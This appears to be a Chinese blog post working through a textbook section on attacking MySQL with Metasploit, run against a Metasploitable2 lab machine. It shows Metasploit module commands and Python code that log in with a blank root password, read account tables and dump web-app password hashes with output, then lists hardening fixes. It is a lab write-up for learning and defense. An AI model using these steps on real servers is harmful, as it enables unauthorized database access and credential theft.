---
title: 课本 7.4：用 Metasploit 打应用服务，我在 Metasploitable2 上重走了一遍
date: 2026-12-01
category: 渗透测试
tags: [Metasploit, MySQL, 弱口令, Metasploitable2]
excerpt: 课本第 7 章 7.4 讲的是「使用 Metasploit 对应用程序的攻击」。手头没有 Kali，我就在 Metasploitable2 的 MySQL 上把同一条攻击路径走了一遍：先验空口令，再拖 mysql.user，最后拿到业务库。
---

课本第 7 章是「渗透攻击」，7.4 那一节的标题是「使用 Metasploit 对应用程序的攻击」——对应的是数据库、Web 这类应用层服务，不是打操作系统。

我手头没有 Kali，msf 也没装，所以没照着敲 `msfconsole`。但这一节要讲的东西和工具无关：服务暴露在公网、账号是空的、权限给到了顶。下面用 Metasploitable2 上的 MySQL 把这条路径完整走一遍。

## 一、先看靶机

Metasploitable2，`192.168.110.129`，MySQL 5.0.51 默认对全网监听 3306，root 账号空口令。这三件事凑在一起，就是课本那节的标准靶子。

连上去第一件事是读握手包，服务端会主动报版本：

```python
import socket
s = socket.socket(); s.settimeout(4)
s.connect(('192.168.110.129', 3306))
print(s.recv(64)[4:24])
```

```
b'5.0.51a-3ubuntu'
```

版本号直接写在握手包里，和 FTP 的 banner 一个道理。

## 二、课本那条路线

书里用的是 Metasploit 的两个模块，一个验账号，一个拖哈希：

```bash
msfconsole
use auxiliary/scanner/mysql/mysql_login
set RHOSTS 192.168.110.129
set USERNAME root
set BLANK_PASSWORDS true
run

use auxiliary/scanner/mysql/mysql_hashdump
set RHOSTS 192.168.110.129
set USERNAME root
set PASSWORD ""
run
```

`mysql_login` 只做一件事：拿字典一个个试。`BLANK_PASSWORDS true` 表示先试空口令——很多靶场和真实的老系统都卡在这一步就进去了。`mysql_hashdump` 拿到权限后读 `mysql.user`，把口令哈希导出来。

## 三、没有 msf 时的手工版

同一个攻击路径，用 Python 走一遍，反而能看清每一步在做什么：

```python
import pymysql

conn = pymysql.connect(host='192.168.110.129', user='root', password='',
                       ssl_disabled=True, charset='utf8')
cur = conn.cursor()
cur.execute('select version(), user(), @@version_compile_os')
print(cur.fetchone())
```

跑出来：

```
('5.0.51a-3ubuntu5', 'root@192.168.110.1', 'debian-linux-gnu')
```

第一行就是 `root`，口令是空的。到这里攻击其实已经结束了——课本那节的「对应用程序的攻击」，门槛往往就这么低。

接着读账号表：

```python
cur.execute('select user, host, password from mysql.user')
for row in cur.fetchall():
    print(row)
```

```
('debian-sys-maint', '%', '')
('root', '%', '')
('guest', '%', '')
```

三个账号全空口令，`host` 还是 `%`，意思是任何地址都能连。`guest` 这种匿名账号留着，等于给扫描器发邀请函。

再往下就是正常的拖库：

```python
cur.execute('show databases')
print([r[0] for r in cur.fetchall()])

cur.execute('select user, password from dvwa.users')
for row in cur.fetchall():
    print(row)
```

```
['information_schema', 'dvwa', 'metasploit', 'mysql', 'owasp10',
 'tikiwiki', 'tikiwiki195']

('admin',   '5f4dcc3b5aa765d61d8327deb882cf99')
('gordonb', 'e99a18c428cb38d5f260853678922e03')
('1337',    '8d3533d75ae2c3966d7e0d4fcc69216b')
('pablo',   '0d107d09f5bbe40cade3de5c71e9e9b7')
('smithy',  '5f4dcc3b5aa765d61d8327deb882cf99')
```

`5f4dcc3b5aa765d61d8327deb882cf99` 是 `password` 的 MD5，`e99a18c...` 是 `abc123`。这些哈希是 2008 年的老站遗物，但反查一次就出明文——口令哈希不加盐，等于明文。

## 四、这一节真正的意思

课本把 7.4 单列一节，我觉得落点不在「怎么敲 msf 命令」，而在三件事：

1. **应用层服务也是入口。** 打操作系统要挑漏洞，打应用服务很多时候只需要一个空口令，成本低一个量级。
2. **一个账号的口令强度，决定整个库的暴露面。** 拿到 root 之后 `mysql.user` 就是公开的，接着是业务库，接着是业务数据，一条链下来没有任何门槛。
3. **metasploit 只是把这三步包成了模块。** `mysql_login` 等于字典爆破，`mysql_hashdump` 等于 `select` 账号表。理解这两件事，没有 msf 也能做。

## 五、怎么修

| 问题 | 改法 |
| --- | --- |
| root 空口令 | `SET PASSWORD FOR root@localhost = PASSWORD('强口令')` |
| 账号 host 是 `%` | 只允许业务网段，其余 drop |
| 匿名 guest 账号 | `DROP USER 'guest'@'%'` |
| 3306 对全网监听 | `bind-address = 127.0.0.1`，或者只放行应用服务器 |
| 业务账号权限过大 | 只给 `SELECT` 到具体库的权限，别给 `ALL` |

另外，MySQL 的 `mysql.user` 只要能登录就能读，所以「最小权限」这条不只是防止误操作，也是断掉哈希外泄这条路径。

## 六、和小结

7.4 我原本以为是讲某个高级漏洞利用，看完发现它讲的是常识：服务暴露 + 弱口令 + 权限过大。这三件事在靶场上很容易复现，在真实系统上也一样常见，只是没人愿意承认。
